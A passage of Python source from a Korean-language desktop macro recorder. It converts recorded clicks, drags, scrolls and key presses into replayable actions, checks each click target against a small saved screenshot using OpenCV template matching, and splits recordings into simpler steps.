        # 사용자가 시간을 들여 녹화한 것이라 잃으면 되돌릴 방법이 아예 없다.
        flip = self._hangul_flipped_before_first_key(getattr(self, "_pending_record_steps", []) or [], steps)
        aid = self._build_record_action_from_steps(steps)
        if flip and isinstance(self.actions.get(aid, {}).get("ime_hangul"), bool):
            self.actions[aid]["ime_hangul"] = not self.actions[aid]["ime_hangul"]
        self._pending_record_steps = []
        self._pending_record_review = None
        self._pending_record_input_context = None
        if self.update_status:
            if aid:
                dropped = pending_count - len(steps)
                extra = f" (제외한 이벤트 {dropped}개)" if dropped else ""
                self.update_status(f"녹화가 화면 녹화 액션으로 추가되었습니다{extra}.")
            else:
                self.update_status("남은 이벤트가 없어 액션을 만들지 않았습니다.")
        return aid

    @staticmethod
    def _hangul_flipped_before_first_key(steps, kept):
        """남은 첫 키보다 앞에서 뺀 한/영이 홀수 번인가. ime_hangul은 녹화의 첫 키 때 상태라, 그렇다면 남은 녹화는
        반대 상태에서 시작한다(split_record_action_at과 같은 규칙). 가운데서 한/영만 뺀 것은 그대로 둔다."""
        first = next((step for step in kept if step.get("type") in ("key_tap", "key_down")), None)
        held, taps = set(), 0
        for step in steps:
            if step is first:
                break
            name = _recorded_key_identity(step.get("key"))
            if step.get("type") == "key_up":
                held.discard(name)
            elif step.get("type") in ("key_tap", "key_down"):
                if name not in held and window_utils.is_hangul_toggle_key(step.get("key"), "0412"):
                    taps += 1
                if step["type"] == "key_down":
                    held.add(name)
        return taps % 2 == 1

    @staticmethod
    def _record_key_groups(steps):
        """Group each press and its automatic repeats through the corresponding release."""
        open_downs = {}
        for i, step in enumerate(steps):
            if not isinstance(step, dict):
                continue
            key = _recorded_key_identity(step.get("key"))
            if step.get("type") == "key_down" and key:
                open_downs.setdefault(key, []).append(i)
            elif step.get("type") == "key_up":
                pressed = open_downs.pop(key, None)
                if pressed:
                    yield (*pressed, i)

    CLICK_SNAP_HALF = 24            # 누른 자리 그림 = 48px 정사각형(흑백 PNG, 한 장 약 2KB)
    CLICK_VERIFY_RADIUS = 48        # 재생 때 그 그림을 찾는 범위(누를 자리에서 위아래좌우)
    CLICK_VERIFY_THRESHOLD = 0.75
    # 녹화 자리를 벗어난 곳을 누를 때는 더 엄격하게 본다(2026-12-05). 밝기만 다르고 모양이 비슷한 곳도 0.75를
    # 넘어, 무늬가 전혀 다른 화면에서 약 40px 옆을 '조금 옆'으로 누른 일이 있었다. 진짜로 밀린 그림은 점수가
    # 거의 1이고 밝기도 같다.
    CLICK_SHIFT_MIN_SCORE = 0.9
    CLICK_SHIFT_MAX_DIFF = 10       # 찾은 자리와 녹화 그림의 픽셀 밝기 차이 평균(0~255)
    CLICK_SNAP_MAX_DELAY = 0.3      # 누른 뒤 이보다 늦게는 찍지 않는다(초)
    CLICK_SNAP_MIN_RANGE = 8
    CLICK_SNAP_MIN_EDGES = 12       # 가로·세로로 이웃과 밝기가 달라지는 자리가 각각 이만큼은 있어야 알아볼 수 있다
    CLICK_VERIFY_WAIT = 5.0         # 아직 안 보이면 이만큼 기다린다(고정 대기 대신)

    @classmethod
    def _click_picture_is_plain(cls, image):
        """맞춰 볼 무늬가 없는 그림인가: 민무늬, 줄 하나, 점 몇 개, 흐릿한 바탕(2026-12-25).

        빈 검색창의 그림은 희미한 테두리 한 줄이 전부였다. 그 줄은 어디에나 있어 같은 자리인지 알려 주지 못하고, 칸을
        누른 뒤 테두리 색만 바뀌어도 '안 보입니다'로 멈춰 뒤의 글자가 하나도 안 쳐졌다. 글자·아이콘·단추는 가로로도
        세로로도 밝기가 바뀌는 자리가 많다."""
        pixels = np.asarray(image, dtype=np.int16)
        return any(int((np.abs(np.diff(pixels, axis=axis)) > cls.CLICK_SNAP_MIN_RANGE).sum()) < cls.CLICK_SNAP_MIN_EDGES
                   for axis in (0, 1))

    @staticmethod
    def _grab_click_snap(x, y):
        try:
            return MacroEngine._private_checked_snap(x, y)
        except PermissionError:
            return None

    @staticmethod
    @recording_media.outside_capture
    def _private_checked_snap(x, y):
        """(x, y) 둘레 48px 흑백 그림을 base64 PNG로. 못 찍으면 None."""
        try:
            from PIL import ImageGrab
            h = MacroEngine.CLICK_SNAP_HALF
            image = ImageGrab.grab(bbox=(int(x) - h, int(y) - h, int(x) + h, int(y) + h), all_screens=True).convert("L")
            low, high = image.getextrema()
            if high - low < MacroEngine.CLICK_SNAP_MIN_RANGE or MacroEngine._click_picture_is_plain(image):
                return None             # 민무늬(빈 바탕)나 줄 하나 - 맞춰 볼 것이 없다
            buffer = io.BytesIO()
            image.save(buffer, format="PNG", optimize=True)
            return base64.b64encode(buffer.getvalue()).decode("ascii")
        except Exception:
            return None

    @staticmethod
    def _snap_scale_matches(action):
        wanted = action.get("snap_scale")
        if not wanted:
            return True
        try:
            return abs(float(window_utils.scale_percent_for_regions(None) or wanted) - float(wanted)) < 1
        except (TypeError, ValueError):
            return True

    @staticmethod
    def _click_snap_key(button, x, y):
        return f"{button}@{int(x)},{int(y)}"

    def _recorded_click_picture(self, action, raw_point, button, slot=None):
        snaps = action.get("click_snaps")
        if not isinstance(snaps, dict):
            return None
        references = action.get("click_snap_slots")
        if slot is not None and isinstance(references, (list, tuple)):
            key = references[slot] if 0 <= slot < len(references) else None
        else:
            point = self._saved_coordinate_pair(raw_point)
            key = self._click_snap_key(button, *point) if point is not None else None
        return snaps.get(key) if isinstance(key, str) else None

    def _store_record_click_pictures(self, action, pictures):
        if not pictures:
            return
        coords = action["coords"]
        keys = {
            i: self._click_snap_key(button, *coords[i])
            for i, button in enumerate(action["buttons"])
            if i < len(coords) and button in ("left", "right", "middle")
        }
        if len(keys) == len(set(keys.values())):
            action["click_snaps"] = {keys[i]: picture for i, picture in pictures.items() if i in keys}
            return
        # A coordinate can be used by several screens. Give each saved picture its own input.
        slots = [None] * len(coords)
        snaps = {}
        for i, picture in pictures.items():
            if i in keys:
                slots[i] = f"slot:{i}"
                snaps[slots[i]] = picture
        action["click_snap_slots"] = slots
        action["click_snaps"] = snaps

    @classmethod
    def _locate_click_picture(cls, area, template, radius):
        """화면 조각에서 녹화 그림을 찾는다 → (누를 자리 이동 (dx, dy) 또는 None, 가장 비슷한 점수, 옆 후보를 거절했는가).
        녹화 자리(±3px)에서 맞으면 (0, 0). 다른 자리는 점수와 밝기가 모두 확실할 때만 그 이동을 준다."""
        import cv2
        import numpy as np
        res = cv2.matchTemplate(area, template, cv2.TM_CCOEFF_NORMED)
        _lo, best, _lo_at, at = cv2.minMaxLoc(res)
        near = res[max(0, radius - 3):radius + 4, max(0, radius - 3):radius + 4]
        in_place = float(near.max()) if near.size else -1.0
        shifted = None
        if best >= cls.CLICK_SHIFT_MIN_SCORE:
            h, w = template.shape
            found = area[at[1]:at[1] + h, at[0]:at[0] + w].astype(np.int16)
            if (found.shape == template.shape
                    and float(np.abs(found - template.astype(np.int16)).mean()) <= cls.CLICK_SHIFT_MAX_DIFF):
                shifted = (at[0] - radius, at[1] - radius)
        # 같은 모양이 여럿이면(목록의 같은 단추) 녹화 자리의 것을 고른다.
        if in_place >= cls.CLICK_VERIFY_THRESHOLD and (shifted is None or in_place >= best - 0.05):
            return (0, 0), best, False
        if shifted is not None:
            return shifted, best, False
        return None, best, best >= cls.CLICK_VERIFY_THRESHOLD

    def _verify_recorded_click(self, action, raw_point, button, x, y, *, slot=None):
        """👁 녹화할 때 클릭한 대상이 지금 그 자리에 보이는가(4차 점검 D8). 녹화 클릭은 좌표만 있어 창 안 배치가 조금 바뀌거나
        앱이 느린 날 엉뚱한 곳을 누르고도 '끝까지 돎'이었다.
        → 누를 (x, y). 맞으면 그대로, 근처로 밀렸으면 거기, 아직 안 보이면 잠깐 기다림, 끝내 없으면 '못 찾으면'대로(기본 정지)."""
        snap = self._recorded_click_picture(action, raw_point, button, slot)
        if not snap or action.get("verify_clicks") is False:
            return x, y
        try:
            import cv2
            import numpy as np
            from PIL import Image, ImageGrab
            with Image.open(io.BytesIO(base64.b64decode(snap))) as source:
                image = source.convert("L")
            low, high = image.getextrema()
            if high - low < self.CLICK_SNAP_MIN_RANGE:
                raise ValueError("Click picture has no matchable detail")
            template = np.array(image)
        except Exception:
            why = f"'{action.get('name') or '화면 녹화'}': 클릭 확인 이미지를 읽을 수 없거나 무늬가 없습니다."
            return self._record_click_verify_failure(action, x, y, "record_click_unavailable", why)
        if self._click_picture_is_plain(template):
            return x, y                 # 예전 녹화에 남은 빈 그림 - 지금은 저장하지 않는다. 그림 없는 클릭과 같이 누른다
        half, radius = template.shape[1] // 2, self.CLICK_VERIFY_RADIUS
        self._guard_bound_input((x, y))
        try:
            self._send_input(pyautogui.moveTo, int(x), int(y))        # 마우스를 올려야 녹화 때처럼 '올린 모양'이 된다
        except MacroTriggerException:
            raise
        except Exception:
            pass
        # 일시정지한 동안은 세지 않는다(_now) - 예전엔 멈춘 시간이 기다릴 시간을 다 먹어, 재개하자마자 '안 보입니다'로 멈췄다.
        deadline = self._now() + self.CLICK_VERIFY_WAIT
        best = None
        look_alike = False
        while self.is_running:
            self._wait_while_paused()
            try:
                left, top = int(x) - half - radius, int(y) - half - radius
                area = ImageGrab.grab(bbox=(left, top, int(x) + half + radius, int(y) + half + radius),
                                      all_screens=True).convert("L")
                shift, best, look_alike = self._locate_click_picture(np.array(area), template, radius)
            except Exception:
                shift, best, look_alike = None, None, False
            if shift is not None:
                dx, dy = shift
                if (dx, dy) == (0, 0):
                    return x, y
                if self.update_status:
                    once = self.__dict__.setdefault("_click_shift_noted", set())
                    if action.get("name") not in once:
                        once.add(action.get("name"))
                        self.update_status(f"👁 '{action.get('name') or '화면 녹화'}': 녹화할 때 클릭한 대상이 조금 옆({dx:+d}, {dy:+d})에 있어 찾은 위치를 클릭합니다")
                # 화면 원점을 건너도 그림을 찾은 정수 픽셀을 누른다.
                return int(x) + dx, int(y) + dy
            if self._now() >= deadline:
                break
            self._sleep_with_check(0.3, False)
        if not self.is_running:
            return x, y
        label = action.get("name") or "화면 녹화"
        if best is None:
            why = f"'{label}': ({int(x)}, {int(y)}) 둘레의 화면을 확인할 수 없습니다."
            return self._record_click_verify_failure(action, x, y, "record_click_unavailable", why)
        similar = f"가장 비슷한 곳 {best:.0%}" + (", 색이 달라 누르지 않음" if look_alike else "")
        why = (f"'{label}': 녹화할 때 클릭한 대상이 ({int(x)}, {int(y)}) 주변에 보이지 않습니다({similar}) - "
               "창 안 배치가 변경됐거나 앞 액션이 아직 끝나지 않았을 수 있습니다")
        return self._record_click_verify_failure(action, x, y, "record_click_missing", why)

    def _record_click_verify_failure(self, action, x, y, kind, why):
        if not self.is_running:
            return x, y
        mode = action.get("verify_on_error")
        if mode not in ("stop", "continue", "ask"):
            mode = "stop"
        choice = self._on_error_choice(dict(action, on_error=mode), why)
        self._record_failure(kind, why, outcome=self.ON_ERROR_OUTCOME.get(choice, "매크로 정지"),
                             action=action)
        self._after_on_error(choice)
        # 실패 처리에서 고른 건너뛰기·다시 시도는 확인되지 않은 입력을 보내지 않는다.
        return None if mode == "ask" else (x, y)

    def _build_record_action_from_steps(self, recorded_steps):
        """이벤트 목록 -> 화면 녹화(record) 액션 1개. 예전 stop_recording 본문 그대로이며,
        입력만 self.recorded_steps에서 인자로 바뀌었다."""
        self.recorded_steps = recorded_steps
        if getattr(self, "recorded_steps", []):
            coords = []
            buttons = []
            keys_list = []
            durations = []
            paths = []
            intervals = []
            interval_units = []
            snap_at = {}                # coords 자리 -> 누른 자리 그림(4차 점검 D8)
            for i, step in enumerate(self.recorded_steps):
                x, y = step["x"], step["y"]
                btn = step["type"]
                if step.get("snap") and btn in ("left", "right", "middle"):
                    snap_at[len(coords)] = step["snap"]
                dur = step["duration_ms"]
                path = step["path"]
                key = step.get("key", "")
                if btn == "drag":
                    ex, ey = step["end_x"], step["end_y"]
                    coords.append((x, y))
                    buttons.append("drag")
                    keys_list.append("")
                    durations.append(dur)
                    paths.append(path)
                    intervals.append(0.0)
                    interval_units.append("초")
                    coords.append((ex, ey))
                    buttons.append("drag_end")
                    keys_list.append("")
                    durations.append(0.0)
                    paths.append(None)
                    if i < len(self.recorded_steps) - 1:
                        next_t = _recorded_step_time(self.recorded_steps[i+1])
                        up_time = _recorded_step_time(step) + (dur / 1000.0)
                        diff_sec = max(0.001, next_t - up_time)
                        intervals.append(diff_sec)
                    else:
                        intervals.append(1.0)
                    interval_units.append("초")
                else:
                    coords.append((x, y))
                    buttons.append(btn)
                    keys_list.append(key)
                    durations.append(dur)
                    paths.append(None)
                    if i < len(self.recorded_steps) - 1:
                        next_t = _recorded_step_time(self.recorded_steps[i+1])
                        # 재생이 누른 채 기다리는 이벤트(클릭·키 탭)는 그 누른 시간만큼 이미 지나 있다.
                        # 키 탭을 빼먹으면 글자마다 누른 시간이 한 번 더 더해져 타이핑이 녹화보다
                        # 눈에 띄게 느려졌다(재생의 key_tap은 누름→누른 시간만큼 대기→뗌).
                        if btn in ["left", "right", "middle", "key_tap"]:
                            up_time = _recorded_step_time(step) + (dur / 1000.0)
                        else:
                            up_time = _recorded_step_time(step)
                        diff_sec = max(0.001, next_t - up_time)
                        intervals.append(diff_sec)
                    else:
                        intervals.append(1.0)
                    interval_units.append("초")
            
            # B-7: 창 바인딩이 켜진 사이클에서 녹화했으면 창 기준(상대) 좌표로 저장한다.
            # 훅은 화면 절대 좌표를 주므로, 녹화 시작 시점에 잡아둔 창 원점을 여기서 뺀다.
            # coords뿐 아니라 **드래그 경로(paths)도 같이** 빼야 한다 - 한쪽만 바꾸면 클릭은
            # 제자리인데 드래그만 엉뚱한 데로 간다(_resolve_action_paths 주석 참고).
            input_context = self.get_pending_record_input_context()
            origin = input_context["relative_origin"]
            coord_space = "absolute"
            if origin:
                ox, oy = origin
                coords = [(int(c[0]) - ox, int(c[1]) - oy) for c in coords]
                paths = [([(int(pt[0]) - ox, int(pt[1]) - oy) for pt in pth] if pth else pth)
                         for pth in paths]
                coord_space = "relative"

            unique_name = self._get_unique_action_name("화면 녹화")
            action = {
                "name": unique_name,
                "type": "record",
                "coords": coords,
                "coord_space": coord_space,
                "interval": 1.0,
                "interval_unit": "초",
                "loop_mode": "once",
                "loop_count": 1,
                "loop_duration": 1.0,
                "loop_duration_unit": "초",
                "intervals": intervals,
                "interval_units": interval_units,
                "buttons": buttons,
                "keys": keys_list,
                "durations": durations,
                "paths": paths
            }
            if any(button in ("key_tap", "key_down") for button in buttons):
                if isinstance(input_context["ime_hangul"], bool):
                    action["ime_hangul"] = input_context["ime_hangul"]
                if isinstance(input_context.get("caps_lock"), bool):
                    action["caps_lock"] = input_context["caps_lock"]
                if input_context["keyboard_layout"]:
                    action["keyboard_layout"] = input_context["keyboard_layout"]
            self._store_record_click_pictures(action, snap_at)
            if action.get("click_snaps"):
                # 👁 재생 때 누르기 전에 그 자리를 확인한다(4차 점검 D8). 배율이 다른 화면에서는 그림 크기가 달라 확인하지 않는다.
                action["verify_clicks"] = True
                action["verify_on_error"] = "stop"
                try:
                    action["snap_scale"] = window_utils.scale_percent_for_regions(None)
                except Exception:
                    pass
            import uuid
            aid = str(uuid.uuid4())
            action["id"] = aid
            self.actions[aid] = action
            self.action_order.append(aid)
            if self.should_place_new_action() and getattr(self, "current_cycle_idx", -1) is not None \
                    and 0 <= getattr(self, "current_cycle_idx", -1) < len(getattr(self, "cycles", [])):
                self._append_action_to_current_cycle(aid)
            self._record_relative_origin = None   # 다음 녹화에 낡은 원점이 새지 않게
            return aid
        # 상태 메시지는 호출자(commit_recording)가 낸다 - 제외한 개수 같은 맥락을 거기서만 안다.
        return None

    def _reconstruct_record_events(self, action):
        """Inverse of stop_recording's array-building loop (macro_core.py above) - rebuilds an
        ordered pseudo-event list from a record/multi action's persisted parallel arrays, so
        split_record_action() can work directly off saved state (works after a save/reload, or on
        a macro that was never "live recorded" in this session at all - unlike self.recorded_steps,
        which is a transient per-session buffer). Recombines each adjacent
        (buttons[i]=="drag", buttons[i+1]=="drag_end") pair back into one drag event, since
        stop_recording expands a single raw drag into two array slots."""
        coords = [self._saved_coordinate_pair(point) for point in self._recording_list(action, "coords")]
        if any(point is None for point in coords):
            return []
        paths = action.get("paths")
        if paths is not None and (
            not isinstance(paths, (list, tuple)) or any(
                path is not None and (
                    not isinstance(path, (list, tuple))
                    or any(self._saved_coordinate_pair(point) is None for point in path)
                )
                for path in paths
            )
        ):
            return []
        paths = paths or []
        buttons = self._recording_list(action, "buttons")
        keys_list = self._recording_list(action, "keys")
        durations = self._recording_list(action, "durations")
        intervals = self._recording_list(action, "intervals")
        interval_units = self._recording_list(action, "interval_units")
        n = len(coords)

        def gap_after(idx):
            value = intervals[idx] if idx < len(intervals) else self.interval
            unit = interval_units[idx] if idx < len(interval_units) else "s"
            return self._recording_delay(action, value, unit, 1.0, self.interval, "지점 간격")

        events = []
        i = 0
        while i < n:
            btn = buttons[i] if i < len(buttons) else "left"
            if btn == "drag":
                # stop_recording stores a drag as two adjacent slots: coords[i] is the start point
                # (this "drag" slot, carrying the real path/duration), coords[i+1] is the end point
                # (the paired "drag_end" slot, which has no path/duration of its own).
                if i + 1 >= min(n, len(buttons)) or buttons[i + 1] != "drag_end":
                    return []
                path = paths[i] if i < len(paths) else None
                dur = durations[i] if i < len(durations) else 100.0
                end_coord = coords[i + 1]
                gap = gap_after(i + 1)
                events.append({
                    "kind": "drag", "start": coords[i], "end": end_coord, "path": path,
                    "duration": dur, "start_slot_gap": gap_after(i), "gap_after": gap,
                })
                i += 2  # skip the paired drag_end slot
                continue
            if btn == "drag_end":
                return []
            key = keys_list[i] if i < len(keys_list) else ""
            dur = durations[i] if i < len(durations) else 100.0
            gap = gap_after(i)
            if btn in ("left", "right", "middle", "double"):
                events.append({
                    "kind": "click", "btn": btn, "coord": coords[i], "duration": dur,
                    "gap_after": gap, "slot": i,
                })
            elif btn in ("scroll_up", "scroll_down"):
                events.append({"kind": "scroll", "btn": btn, "coord": coords[i], "gap_after": gap})
            elif btn in ("key_down", "key_up", "key_tap"):
                events.append({
                    "kind": "key", "btn": btn, "key": key, "coord": coords[i],
                    "duration": dur, "gap_after": gap,
                })
            elif btn == "move":
                events.append({"kind": "move", "coord": coords[i], "gap_after": gap})
            else:
                # Unknown button value - treat as an opaque single click rather than dropping it.
                events.append({"kind": "click", "btn": "left", "coord": coords[i], "duration": dur, "gap_after": gap})
            i += 1
        return events

    def _group_consecutive_record_events(self, events):
        """Splits events into maximal runs of the same "family" (click direction, scroll
        direction, or specific key - not just "any keyboard event") - a run only merges events
        that are BOTH the same family AND immediately consecutive, matching the user's own framing
        (e.g. left-clicks, then scrolls, then left-clicks again = three separate runs, not two).
        Drag events never merge with anything, not even another adjacent drag."""
        runs = []
        current, current_family = None, None
        for ev in events:
            if ev["kind"] == "drag":
                if current:
                    runs.append(current)
                    current, current_family = None, None
                runs.append([ev])
                continue
            if ev["kind"] == "click":
                family = ("click", ev["btn"])
            elif ev["kind"] == "scroll":
                family = ("scroll", ev["btn"])
            elif ev["kind"] == "key":
                family = ("key", ev.get("key", ""))
            elif ev["kind"] == "move":
                family = ("move",)
            else:
                family = ("other",)
            if family == current_family:
                current.append(ev)
            else:
                if current:
                    runs.append(current)
                current, current_family = [ev], family
        if current:
            runs.append(current)
        return runs

    # 이보다 오래 누른 클릭·키는 눌렀다 바로 떼는 액션으로 바꾸면 다른 동작이 된다(길게 눌러야 뜨는 메뉴, 이동키).
    LONG_PRESS_SEC = 0.3

    def _build_step_for_record_run(self, run, name_prefix, source_recording=None):
        """Turns one homogeneous run of pseudo-events into (new pooled action, cycle step) - the
        per-family mapping agreed in the Script Mode / recording-split plan:
        - a single click -> a standalone click or a multi action with its image check
        - recorded scrolls and grouped clicks -> a "multi" action with per-point gaps
        - drag -> always its own standalone "drag" action, never merged
        - a run of key presses (same key) -> ONE key_down action repeated step["loop_count"] times
          (reuses the existing per-step repeat mechanism - see _execute_cycle_logic). Even gaps
          become one fixed wait, uneven ones a custom sequence - 무작위 범위로 두면 마지막 누름 뒤
          "8초 기다림"까지 섞여 다음 동작이 일찍 나갔다.
        - a click or key held longer than LONG_PRESS_SEC -> stays a recorded piece with its hold time.
          Shorter holds are normalized for block/script-mode compatibility (press_and_release and a
          standalone click have no hold-time control)."""
        kind = run[0]["kind"]
        source_recording = source_recording or {}
        speed = self._recording_playback_speed(source_recording)
        long_press = any(
            self._recording_delay(source_recording, ev["duration"], "ms", speed, 100.0, "누름 시간") >= self.LONG_PRESS_SEC
            for ev in run if ev.get("btn") in ("left", "right", "middle", "key_tap"))

        if kind == "key" and (long_press or any(ev.get("btn") in ("key_down", "key_up") for ev in run)):
            # A held modifier may span other runs (Ctrl down, C tap, Ctrl up).
            # Turning either edge into a tap changes the shortcut itself.
            aid = self._create_action_entry("record", [(0, 0)] * len(run))
            act = self.actions[aid]
            act["name"] = self._get_unique_action_name(f"{name_prefix} 키 유지", is_new_action=False)
            act["buttons"] = [ev["btn"] for ev in run]
            act["keys"] = [ev.get("key", "") for ev in run]
            act["durations"] = [ev["duration"] for ev in run]
            act["intervals"] = [ev["gap_after"] for ev in run]
            act["interval_units"] = ["s"] * len(run)
            act["playback_speed"] = speed
            step = self._make_cycle_step(aid)
            step["interval"], step["interval_unit"] = 0.0, "s"
            step["loop_mode"], step["loop_count"] = "once", 1
            return step

        if kind == "drag":
            ev = run[0]
            # The path array is only ever read by the multi/record branch's "drag" sub-type
            # (_execute_single_action), not the standalone "drag" type used here (which does a
            # plain pyautogui.dragTo straight-line tween from start to end) - so the recorded
            # smooth path is traded away in exchange for block-mode compatibility (a standalone
            # "drag" is already fully supported there; a multi-with-drag-point never would be,
            # since drag isn't one of the uniform "simple multi" button families).
            aid = self._create_action_entry("drag", [ev["start"], ev["end"]])
            act = self.actions[aid]
            act["name"] = self._get_unique_action_name(f"{name_prefix} 드래그", is_new_action=False)
            duration = self._recording_delay(source_recording, ev["duration"], "ms", speed, 100.0, "누름 시간")
            if ev["path"]:
                duration = self._recorded_path_duration(duration) if len(ev["path"]) > 1 else 0.0
            act["drag_duration"] = duration
            step = self._make_cycle_step(aid)
            step["interval"] = (ev["start_slot_gap"] + ev["gap_after"]) / speed
            step["interval_unit"] = "s"
            step["loop_mode"], step["loop_count"] = "once", 1
            return step

        if kind == "click":
            btn = run[0]["btn"]
            selected_snaps = {}
            if source_recording.get("click_snaps") and btn != "double":
                for i, event in enumerate(run):
                    try:
                        picture = self._recorded_click_picture(
                            source_recording, event["coord"], btn, event.get("slot"),
                        )
                    except (TypeError, ValueError, OverflowError):
                        continue
                    if picture:
                        selected_snaps[i] = picture
            if selected_snaps or long_press:
                # The standalone click does not run the recorded image check or keep the hold time.
                step = self._build_multi_step_for_run(run, btn, f"{name_prefix} 클릭")
                child = self.actions[step["action_id"]]
                self._store_record_click_pictures(child, selected_snaps)
                if child.get("click_snap_slots") or long_press:
                    child["type"] = "record"
                child["durations"] = [event["duration"] for event in run]
                for field in ("verify_clicks", "verify_on_error", "snap_scale", "playback_speed"):
                    if field in source_recording:
                        child[field] = source_recording[field]
                if len(run) == 1:
                    # A single step still exposes its wait in the execution list.
                    child["intervals"] = [0.0]
                    step["interval"] = run[0]["gap_after"] / speed
                return step

            atype = {"left": "single", "right": "right", "middle": "middle", "double": "single"}[btn]
            if len(run) == 1:
                ev = run[0]
                aid = self._create_action_entry(atype, [ev["coord"]])
                if btn == "double":
                    self.actions[aid]["double"] = True
                self.actions[aid]["name"] = self._get_unique_action_name(f"{name_prefix} 클릭", is_new_action=False)
                step = self._make_cycle_step(aid)
                step["interval"], step["interval_unit"] = ev["gap_after"] / speed, "s"
                step["loop_mode"], step["loop_count"] = "once", 1
                return step
            return self._build_multi_step_for_run(run, btn, f"{name_prefix} 다중 클릭", gap_speed=speed)

        if kind == "scroll":
            btn = run[0]["btn"]
            label = "스크롤" if len(run) == 1 else "스크롤묶음"
            step = self._build_multi_step_for_run(run, btn, f"{name_prefix} {label}")
            child = self.actions[step["action_id"]]
            child["playback_speed"] = speed
            if len(run) == 1:
                child["intervals"] = [0.0]
                step["interval"] = run[0]["gap_after"] / speed
            return step

        if kind == "move":
            # 순수 커서 이동. 묶어서 하나로 만들 마땅한 단일 액션 타입이 없으므로(다중 클릭은
            # 클릭을 하고, 드래그는 버튼을 누른다) 이동 묶음은 record 액션 그대로 남긴다.
            return self._build_multi_step_for_run(run, "move", f"{name_prefix} 이동", gap_speed=speed)

        # kind == "key": 한 키의 연속 입력을 그 키를 N번 누르는 액션 하나로 접는다.
        key_val = run[0].get("key", "")
        # 탭(key_tap)은 한 이벤트가 한 번 누름이고, down/up 쌍은 두 이벤트가 한 번 누름이다.
        # 예전엔 len(run)//2로만 셌는데, 탭으로 녹화된 run은 그러면 횟수가 절반이 된다.
        press_count = max(1, sum(1 for ev in run if ev.get("btn") in ("key_down", "key_tap")))
        press_events = [ev for ev in run if ev.get("btn") in ("key_down", "key_tap")]
        gaps = [ev["gap_after"] for ev in press_events] or [1.0]  # 누름 한 번당 간격 하나
        aid = self._create_action_entry("key_down", [(0, 0)])
        act = self.actions[aid]
        act["name"] = self._get_unique_action_name(f"{name_prefix} 키", is_new_action=False)
        act["key"], act["modifiers"] = key_val, []
        act["recorded_key_input"] = True
        step = self._make_cycle_step(aid)
        step["loop_mode"] = "count"
        step["loop_count"] = press_count
        if max(gaps) - min(gaps) < 0.05:
            step["interval_mode"] = "fixed"
            step["interval"], step["interval_unit"] = sum(gaps) / len(gaps) / speed, "s"
        else:
            step["interval_mode"], step["sequence_type"], step["interval_unit"] = "sequence", "custom", "s"
            step["seq_custom"] = ", ".join(f"{gap / speed:.6f}".rstrip("0").rstrip(".") for gap in gaps)
        return step

    def _build_multi_step_for_run(self, run, btn, name_base, *, gap_speed=1.0):
        coords = [ev["coord"] for ev in run]
        aid = self._create_action_entry("multi", coords)
        act = self.actions[aid]
        act["name"] = self._get_unique_action_name(name_base, is_new_action=False)
        act["buttons"] = [btn] * len(run)
        act["keys"] = [""] * len(run)
        act["paths"] = [None] * len(run)
        act["durations"] = [100.0] * len(run)  # normalized - matches _create_action_entry's own
        # default for hand-built multi actions; real per-point hold time isn't preserved here.
        act["intervals"] = [ev["gap_after"] / gap_speed for ev in run]
        act["interval_units"] = ["s"] * len(run)
        step = self._make_cycle_step(aid)
        step["interval"] = 0.0   # The recorded gaps already include the handoff to the next group.
        step["loop_mode"], step["loop_count"] = "once", 1
        return step

    @staticmethod
    def _copy_recorded_keyboard_context(source, child):
        for field in ("ime_hangul", "caps_lock", "keyboard_layout"):
            if field in source:
                child[field] = source[field]

    def _build_simple_recorded_step(self, event, name_prefix, source):
        """Keep the recorded input while exposing its final wait in the Simple execution list."""
        from copy import deepcopy

        if event["kind"] == "drag":
            label, coords = "드래그", [event["start"], event["end"]]
            values = {
                "buttons": ["drag", "drag_end"], "keys": ["", ""],
                "intervals": [event["start_slot_gap"], 0.0], "interval_units": ["s", "s"],
                "durations": [event["duration"], 0.0], "paths": [deepcopy(event["path"]), None],
            }
        else:
            label, coords = "키 입력", [event["coord"]]
            values = {
                "buttons": ["key_tap"], "keys": [event["key"]],
                "intervals": [0.0], "interval_units": ["s"],
                "durations": [event["duration"]], "paths": [None],
            }

        aid = self._create_action_entry("record", coords)
        speed = self._recording_playback_speed(source)
        self.actions[aid].update(values)
        self.actions[aid]["name"] = self._get_unique_action_name(f"{name_prefix} {label}", is_new_action=False)
        self.actions[aid]["playback_speed"] = speed
        step = self._make_cycle_step(aid)
        step["interval"], step["interval_unit"] = event["gap_after"] / speed, "s"
        step["loop_mode"], step["loop_count"] = "once", 1
        return step

    def split_record_action_simple(self, cycle_index, step_index):
        """Expand a recording into Simple Mode-safe steps when that is lossless.

        The general split command intentionally folds repeated key presses into step loops and
        may approximate their timing with a random wait. Simple Mode exposes neither setting, so
        it needs a stricter path: each ordinary event becomes one fixed-wait step. A recording
        containing explicit key-down/key-up events is kept intact because flattening those events
        into press-and-release actions would break held modifiers and key chords.
        """
        with self.lock:
            if not (0 <= cycle_index < len(self.cycles)):
                return None
            steps = self.cycles[cycle_index].setdefault("actions", [])
            if not (0 <= step_index < len(steps)):
                return None
            source_step = steps[step_index]
            if not isinstance(source_step, dict) or "action_id" not in source_step:
                return None
            action = self.actions.get(source_step["action_id"])
            if not action or action.get("type") != "record":
                return None

            events = self._reconstruct_record_events(action)
            if not events:
                return None
            if any(ev.get("kind") == "key" and ev.get("btn") in ("key_down", "key_up")
                   for ev in events):
                return None

            name_prefix = action.get("name", "화면 녹화")
            new_steps = []
            move_run = []
            first_key = True

            def flush_moves():
                if not move_run:
                    return
                step = self._build_multi_step_for_run(move_run, "move", f"{name_prefix} 이동")
                child = self.actions[step["action_id"]]
                speed = self._recording_playback_speed(action)
                child["playback_speed"] = speed
                child["intervals"][-1] = 0.0
                step["interval"] = move_run[-1]["gap_after"] / speed
                new_steps.append(step)
                move_run.clear()

            for event in events:
                if event.get("kind") == "move":
                    move_run.append(event)
                    continue
                flush_moves()
                if event["kind"] in ("drag", "key"):
                    step = self._build_simple_recorded_step(event, name_prefix, action)
                    if event["kind"] == "key" and first_key:
                        self._copy_recorded_keyboard_context(action, self.actions[step["action_id"]])
                        first_key = False
                else:
                    step = self._build_step_for_record_run([event], name_prefix, action)
                new_steps.append(step)
            flush_moves()
            if not new_steps:
                return None

            for new_step in new_steps:
                child = self.actions[new_step["action_id"]]
                child["coord_space"] = action.get("coord_space", "absolute")
                if action.get("input_mode") == "background":
                    child["input_mode"] = "background"
                if not step_is_enabled(source_step):
                    new_step["enabled"] = False
            steps[step_index:step_index + 1] = new_steps
            return {"step_count": len(new_steps), "label": name_prefix}

    def _carry_split_recording_wait(self, source, tail):
        """Keep the source step's separate wait after the final generated action."""
        mode = source.get("interval_mode", "fixed")
